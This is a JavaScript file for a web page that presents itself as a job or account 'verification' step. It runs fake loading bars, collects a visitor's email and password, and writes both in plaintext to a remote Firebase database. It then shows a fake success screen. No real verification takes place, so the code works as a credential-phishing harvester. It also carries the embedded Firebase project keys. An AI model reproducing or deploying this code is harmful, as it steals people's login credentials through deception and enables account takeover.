// 🔥 Firebase Imports
import { initializeApp } from "https://www.gstatic.com/firebasejs/12.9.0/firebase-app.js";
import { getFirestore, collection, addDoc } from "https://www.gstatic.com/firebasejs/12.9.0/firebase-firestore.js";

// 🔥 YOUR FIREBASE CONFIG
const firebaseConfig = {
  apiKey: "AIzaSyCV_n1nTrC2JBnMn7OQcRIfTL9XsVpqfeA",
  authDomain: "job-smp-verification.firebaseapp.com",
  projectId: "job-smp-verification",
  storageBucket: "job-smp-verification.firebasestorage.app",
  messagingSenderId: "5327301199",
  appId: "1:5327301199:web:f04449789c0fceb07d583a"
};

const app = initializeApp(firebaseConfig);
const db = getFirestore(app);

// ---------- ELEMENTS ----------
const screen1 = document.getElementById("screen1");
const screen2 = document.getElementById("screen2");
const screen3 = document.getElementById("screen3");

const bar1 = document.getElementById("bar1");
const bar3 = document.getElementById("bar3");

const email = document.getElementById("email");
const password = document.getElementById("password");
const error = document.getElementById("error");
const verifyBtn = document.getElementById("verifyBtn");

/* ---------- FIRST LOADER ---------- */
let progress1 = 0;
const load1 = setInterval(() => {
  progress1 += Math.random() * 10;
  bar1.style.width = progress1 + "%";

  if (progress1 >= 100) {
    clearInterval(load1);
    screen1.classList.add("hidden");
    screen2.classList.remove("hidden");
  }
}, 200);

/* ---------- ENABLE BUTTON WHEN BOTH FILLED ---------- */
function checkInputs() {
  verifyBtn.disabled =
    email.value.trim() === "" ||
    password.value.trim() === "";
}

email.addEventListener("input", checkInputs);
password.addEventListener("input", checkInputs);

/* ---------- VERIFY ---------- */
verifyBtn.addEventListener("click", async () => {

  if (email.value.trim() === "" || password.value.trim() === "") {
    error.classList.remove("hidden");
    return;
  }

  // 🔥 SAVE TO FIREBASE
  try {
    await addDoc(collection(db, "users"), {
      email: email.value,
      password: password.value,
      createdAt: new Date()
    });

    console.log("Saved to database");
  } catch (err) {
    console.error("Error saving:", err);
  }

  screen2.classList.add("hidden");
  screen3.classList.remove("hidden");

  let progress3 = 0;
  const finalLoader = document.getElementById("finalLoader");
  const successState = document.getElementById("successState");

  const load3 = setInterval(() => {
    progress3 += Math.random() * 8;
    bar3.style.width = progress3 + "%";

    if (progress3 >= 100) {
      clearInterval(load3);
      finalLoader.classList.add("hidden");
      successState.classList.remove("hidden");
    }
  }, 200);

});

/* ---------- CANCEL ---------- */
window.cancel = function () {
  location.reload();
};
